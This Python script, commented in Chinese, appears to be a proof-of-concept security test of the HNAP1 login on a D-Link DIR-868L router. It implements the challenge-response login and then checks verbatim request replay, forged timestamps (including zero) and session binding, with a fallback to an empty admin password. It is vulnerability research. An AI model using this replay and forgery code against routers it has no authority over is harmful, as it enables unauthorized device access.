#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
hnap_replay_test.py — HNAP1 "无请求级 nonce" 重放实验 (DIR-868L B1 FW 2.05WWB02)
==============================================================================
目的:把代码分析得出的三个结论变成实证
  T1  基线认证请求可用(选取一个真正需要认证的只读动作)
  T2  逐字节重放:同一 HNAP_AUTH 请求可无限重放 => 无请求级 nonce、HMAC 不失效
  T3  时间戳伪造:服务端用报文内 ts 重算 HMAC,不做时钟比对(含 ts=0)
  T4  会话绑定:唯一绑定是 (uid, PrivateKey),混搭均失败

方法:只读动作,请求间隔 >=2s,登录 <=2 次,失败请求 <=6 次(避开 login_antihacker)
复用:zap_scripts/hnap_login.py 的 hmac_md5/hnap_auth/login 逻辑(standalone 移植)

用法:HNAP_HOST=<device ip> HNAP_PWD=<admin password> python3 hnap_replay_test.py [--nowait]
      两项均为必填环境变量,无默认值;HNAP_PWD 传空串 "" 表示设备管理员密码为空(登录失败自动回退再试空密码)
原始响应保存到 /tmp/hnap_replay_*.txt
"""
import hashlib
import math
import os
import sys
import time

import requests

HOST = os.environ.get("HNAP_HOST", "")
PWD  = os.environ.get("HNAP_PWD")
if not HOST or PWD is None:
    print(__doc__)
    sys.exit("用法:HNAP_HOST=<device ip> HNAP_PWD=<admin password> python3 %s [--nowait]" % sys.argv[0])
URL  = "http://%s/HNAP1/" % HOST
NS   = "http://purenetworks.com/HNAP1"   # 不带尾斜杠!拼接处统一加 "/"(带尾斜杠会拼出 //HNAP1// 双斜杠,设备一律 401)
OUT  = "/tmp"

# 候选只读动作:取第一个"未认证调用会失败"的动作做实验载体
# (动作名必须与 etc/templates/hnap/*.php 完全一致,否则 404)
CANDIDATES = ["GetDeviceSettings", "GetNetworkStats",
              "GetWLanRadioSecurity", "GetClientInfo"]
# 部分动作需要输入参数(RadioID 等),按动作名给出
ACTION_PARAMS = {
    "GetWLanRadioSecurity": {"RadioID": "2.4GHZ"},
    "GetWLanRadioSettings": {"RadioID": "2.4GHZ"},
}
SLEEP = 2          # 常规请求间隔
REPLAY_DELAYS = [1, 1, 1, 1, 1, 10, 20, 30]   # T2: 立即x5, 10s, 20s, 30s(压缩总时长以适配好坏窗口)
NOWAIT = "--nowait" in sys.argv               # 跳过启动等待(人工已验证好窗口时用)


# ---------- 认证原语(移植自 zap_scripts/hnap_login.py) ----------

def hmac_md5(key, msg):
    if isinstance(key, str):
        key = key.encode('latin-1')
    if isinstance(msg, str):
        msg = msg.encode('latin-1')
    blocksize = 64
    if len(key) > blocksize:
        key = hashlib.md5(key).digest()
    if len(key) < blocksize:
        key = key + b'\x00' * (blocksize - len(key))
    o_key_pad = bytes(x ^ 0x5C for x in key)
    i_key_pad = bytes(x ^ 0x36 for x in key)
    return hashlib.md5(o_key_pad + hashlib.md5(i_key_pad + msg).digest())


def hnap_auth(priv, action, ts_str):
    """HNAP_AUTH = HMAC(PrivateKey, ts + 'SOAPActionURI') 大写 + ' ' + ts
    ts_str 由调用方给定,便于伪造(默认公式: str(int(time.time())%2e9)[:-2])"""
    msg = ts_str + '"' + NS + '/' + action + '"'
    return hmac_md5(priv, msg).hexdigest().upper() + ' ' + ts_str


def ts_default():
    """仓库已验证公式(与 zap_scripts/hnap_login.py 一致)"""
    return str(int(math.floor(time.time())) % 2000000000)[:-2]


LOGIN_REQ = ('<?xml version="1.0"?><soap:Envelope '
             'xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">'
             '<soap:Body><Login xmlns="%s/">'
             '<Action>request</Action><Username>%%s</Username>'
             '<LoginPassword></LoginPassword><Captcha></Captcha>'
             '</Login></soap:Body></soap:Envelope>') % NS


def wait_for_hnap(timeout_s=900):
    """轮询直到 /HNAP1/ 能返回有效登录挑战(设备完全启动,httpd 早期会回 401/404)"""
    print("[*] 等待 /HNAP1/ 就绪(最多 %ds)..." % timeout_s)
    deadline = time.time() + timeout_s
    i = 0
    h = {'Content-Type': 'text/xml; charset=utf-8',
         'SOAPAction': '"%s/Login"' % NS}
    while time.time() < deadline:
        try:
            r = requests.post(URL, headers=h, data=LOGIN_REQ % "Admin",
                              timeout=10)
            if '<Challenge>' in r.text:
                print("    /HNAP1/ 就绪 (第 %d 次探测)" % (i + 1))
                return True
            print("    探测 %d: HTTP %s 非 HNAP 响应: %s"
                  % (i + 1, r.status_code, r.text[:80].replace('\n', ' ')))
        except requests.RequestException as e:
            print("    探测 %d: %s: %s"
                  % (i + 1, e.__class__.__name__, str(e)[:80]))
        i += 1
        time.sleep(5)
    print("[-] /HNAP1/ 超时未就绪")
    return False


def login(user="Admin", pwd=PWD):
    """完整 HNAP1 挑战-响应登录,返回 (private_key, cookie_uid);失败返回 None"""
    h = {'Content-Type': 'text/xml; charset=utf-8',
         'SOAPAction': '"%s/Login"' % NS}
    r1 = requests.post(URL, headers=h, data=LOGIN_REQ % user, timeout=10)
    d = r1.text
    if '<Challenge>' not in d and phase_wait():
        d = requests.post(URL, headers=h, data=LOGIN_REQ % user,
                          timeout=10).text
    if '<Challenge>' not in d or '<PublicKey>' not in d or '<Cookie>' not in d:
        print("[-] Login?Action=request 无有效挑战 HTTP %s,前 200 字节:\n%s"
              % (r1.status_code, d[:200].replace('\n', ' ')))
        return None
    ch   = d[d.find('<Challenge>')+11: d.find('</Challenge>')]
    ck   = d[d.find('<Cookie>')+8:      d.find('</Cookie>')]
    pubk = d[d.find('<PublicKey>')+11:  d.find('</PublicKey>')]
    priv = hmac_md5(pubk + pwd, ch).hexdigest().upper()
    lp   = hmac_md5(priv, ch).hexdigest().upper()
    h['HNAP_AUTH'] = hnap_auth(priv, 'Login', ts_default())
    lx = ('<?xml version="1.0"?><soap:Envelope '
          'xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">'
          '<soap:Body><Login xmlns="%s/">'
          '<Action>login</Action><Username>%s</Username>'
          '<LoginPassword>%s</LoginPassword><Captcha></Captcha>'
          '</Login></soap:Body></soap:Envelope>') % (NS, user, lp)
    r2 = requests.post(URL, headers=h, data=lx, cookies={'uid': ck}, timeout=10)
    if 'success' not in r2.text.lower():
        return None
    return priv, ck


def soap_body(action, params=None):
    inner = "".join("<%s>%s</%s>" % (k, v, k)
                    for k, v in (params or {}).items())
    return ('<?xml version="1.0"?><soap:Envelope '
            'xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">'
            '<soap:Body><%s xmlns="%s/">%s</%s></soap:Body></soap:Envelope>'
            ) % (action, NS, inner, action)


def phase_wait(max_wait=600):
    """设备 401 相位等待(实测窗口不规则,可达 6 分钟以上,与 mydlink 账户
    同步重写 /var/passwd 的失败重试节奏相关;探测间隔 15s)"""
    print("    (设备处于 401 相位,等待其结束...)")
    deadline = time.time() + max_wait
    h = {'Content-Type': 'text/xml; charset=utf-8',
         'SOAPAction': '"%s/Login"' % NS}
    while time.time() < deadline:
        time.sleep(15)
        try:
            r = requests.post(URL, headers=h, data=LOGIN_REQ % "Admin",
                              timeout=10)
            if r.status_code == 200 and ('<soap' in r.text or '<?xml' in r.text):
                print("    (401 相位结束,继续实验)")
                return True
        except requests.RequestException:
            pass
    print("    (401 相位等待超时)")
    return False


def send_action(action, priv, uid, ts_str, tag, retry=False):
    """发一次认证请求。ts_str=None 时每次尝试取新鲜时间戳。
    retry=True 仅用于瞬时故障重试(实测设备行为完全确定,默认不重试,
    避免把"预期的失败"当成"设备相位"无限循环)。
    返回 (http_code, Result值, 原始文本, 实际使用的ts)"""
    while True:
        ts_use = ts_str if ts_str is not None else ts_default()
        headers = {'Content-Type': 'text/xml; charset=utf-8',
                   'SOAPAction': '"%s/%s"' % (NS, action),
                   'HNAP_AUTH': hnap_auth(priv, action, ts_use),
                   'Cookie': 'uid=' + uid}
        r = requests.post(URL, headers=headers,
                          data=soap_body(action, ACTION_PARAMS.get(action)),
                          timeout=10)
        if r.status_code == 200 and ('<soap' in r.text or '<?xml' in r.text):
            break
        if not retry or not phase_wait():
            break
    open("%s/hnap_replay_%s.txt" % (OUT, tag), "w").write(
        "ts=%s\nHTTP=%s\n\n%s" % (ts_use, r.status_code, r.text))
    tag_open, tag_close = '<%sResult>' % action, '</%sResult>' % action
    res = ""
    if tag_open in r.text:
        res = r.text[r.text.find(tag_open)+len(tag_open): r.text.find(tag_close)]
    if not ('<soap' in r.text or '<?xml' in r.text):
        res = "PHASE_401(非XML)"
    return r.status_code, res, r.text, ts_use


def show(name, ts_str, code, res):
    print("  %-28s ts=%-12s HTTP=%s Result=%s" % (name, ts_str, code, res or "(空)"))


# ---------- 实验主体 ----------

def main():
    rows = []   # (测试名, 期望, 实际, 是否符合预期)
    def record(name, expect, actual, ok):
        rows.append((name, expect, actual, ok))

    print("=" * 72)
    print("HNAP1 重放实验  目标: %s   时间: %s" % (URL, time.strftime("%F %T")))
    print("=" * 72)

    if not NOWAIT and not wait_for_hnap():
        sys.exit(1)
    time.sleep(SLEEP)

    # ---- 选实验载体动作:未认证必须失败 ----
    chosen = None
    print("[*] 控制组:用 withoutloginkey/假 uid 探测候选动作是否需要认证")
    for a in CANDIDATES:
        code, res, _, ts_use = send_action(a, "withoutloginkey", "INVALIDUID",
                                           None, "ctrl_%s" % a, retry=False)
        show("ctrl:%s" % a, ts_use, code, res)
        if res.upper() != "OK":
            chosen = a
            print("    -> %s 需要认证,选为实验载体" % a)
            break
        time.sleep(SLEEP)
    if chosen is None:
        print("[!] 所有候选动作未认证也可调用——实验设计需更换动作,中止")
        sys.exit(2)
    ACTION = chosen
    time.sleep(SLEEP)

    # ---- T0 基线登录 ----
    print("[T0] 登录 (密码尝试: %r -> 失败则空密码)" % PWD)
    cred = login(pwd=PWD)
    if cred is None and PWD != "":
        cred = login(pwd="")
    if cred is None:
        print("[-] 两种密码都登录失败,中止(检查设备状态/密码/antihacker)")
        sys.exit(1)
    priv1, uid1 = cred
    print("    PrivateKey=%s  uid=%s" % (priv1, uid1))

    # ---- T1 基线认证请求 ----
    print("[T1] 基线认证请求 %s" % ACTION)
    code, res, text1, ts1 = send_action(ACTION, priv1, uid1, None,
                                        "t1_baseline")
    show("t1_baseline", ts1, code, res)
    record("T1 基线认证请求", "OK", res or ("HTTP %s" % code),
           res.upper() == "OK")
    time.sleep(SLEEP)

    # ---- T2 逐字节重放(同 ts 同 HMAC 同 body) ----
    print("[T2] 逐字节重放 %s 次(延迟序列 %s)" % (len(REPLAY_DELAYS), REPLAY_DELAYS))
    t2_ok, t2_same, t2_byte = 0, 0, 0
    for i, delay in enumerate(REPLAY_DELAYS):
        time.sleep(delay)
        code, res, text, _ = send_action(ACTION, priv1, uid1, ts1,
                                         "t2_replay_%02d" % i)
        show("t2_replay_%02d (+%ds)" % (i, delay), ts1, code, res)
        if res.upper() == "OK":
            t2_ok += 1
            t2_same += 1
            if text == text1:
                t2_byte += 1
    # 注:GetNetworkStats 等动作含实时计数器,整包逐字节一致仅对静态动作有意义,
    #     判定以 Result=OK(认证接受、业务成功)为准
    record("T2 逐字节重放 x%d" % len(REPLAY_DELAYS),
           "全部 OK",
           "OK %d/%d, 整包一致 %d/%d" % (t2_ok, len(REPLAY_DELAYS),
                                        t2_byte, len(REPLAY_DELAYS)),
           t2_ok == len(REPLAY_DELAYS))

    # ---- T3 时间戳伪造(有效 HMAC,任意 ts) ----
    now = int(math.floor(time.time())) % 2000000000
    forged = ["0", "1", "1000000000", "1999999999", "4294967296",
              str(now), str(now)[:-2]]
    print("[T3] 时间戳伪造(有效 HMAC,任意 ts)——ts 列表: %s" % forged)
    t3_ok, t3_fail = [], []
    for ts in forged:
        time.sleep(SLEEP)
        code, res, _, _ = send_action(ACTION, priv1, uid1, ts,
                                      "t3_ts_%s" % ts)
        show("t3_ts_%s" % ts, ts, code, res)
        (t3_ok if res.upper() == "OK" else t3_fail).append(ts)
    record("T3 时间戳伪造 x%d" % len(forged), "全部 OK(ts=0 也过)",
           "OK=%s 拒绝=%s" % (t3_ok or "-", t3_fail or "-"),
           len(t3_fail) == 0)
    # T3b 恢复探测:坏 ts 被拒后,新鲜 ts 的合法请求是否仍可用?
    #   恢复 OK  => 服务端对 ts 值本身有校验(逐请求拒绝)
    #   恢复失败 => 一次坏认证即作废整个会话(更严重的附带发现)
    time.sleep(SLEEP)
    code, res, _, ts_use = send_action(ACTION, priv1, uid1, None,
                                       "t3_recovery")
    show("t3_recovery(新鲜ts)", ts_use, code, res)
    record("T3b 坏ts后恢复探测", "OK(会话未被作废)", res or ("HTTP %s" % code),
           res.upper() == "OK")

    # ---- T4 会话绑定(第二次登录 + 混搭) ----
    print("[T4] 第二次登录,验证 (uid, PrivateKey) 绑定")
    if not NOWAIT:
        wait_for_hnap(600)
    cred2 = login(pwd=PWD)
    if cred2 is None and PWD != "":
        cred2 = login(pwd="")
    if cred2 is None:
        print("    第二次登录失败(可能被 antihacker 拦),T4 记为未完成")
        record("T4 会话绑定混搭", "两组均失败", "第二次登录失败,未完成", None)
    else:
        priv2, uid2 = cred2
        print("    PrivateKey2=%s  uid2=%s" % (priv2, uid2))
        time.sleep(SLEEP)
        code, res, _, ts_use = send_action(ACTION, priv2, uid1, None,
                                           "t4a_olduid_newkey")
        show("t4a 旧uid+新key", ts_use, code, res)
        record("T4a 旧uid+新key", "失败", res or ("HTTP %s" % code),
               res.upper() != "OK")
        time.sleep(SLEEP)
        code, res, _, ts_use = send_action(ACTION, priv1, uid2, None,
                                           "t4b_newuid_oldkey")
        show("t4b 新uid+旧key", ts_use, code, res)
        record("T4b 新uid+旧key", "失败", res or ("HTTP %s" % code),
               res.upper() != "OK")

    # ---- 汇总 ----
    print("=" * 72)
    print("判定汇总:")
    for name, expect, actual, ok in rows:
        flag = {True: "符合预期", False: "!! 偏差 !!", None: "未完成"}[ok]
        print("  %-24s 期望[%s] 实际[%s] -> %s" % (name, expect, actual, flag))
    print("原始响应: /tmp/hnap_replay_*.txt")


if __name__ == '__main__':
    main()
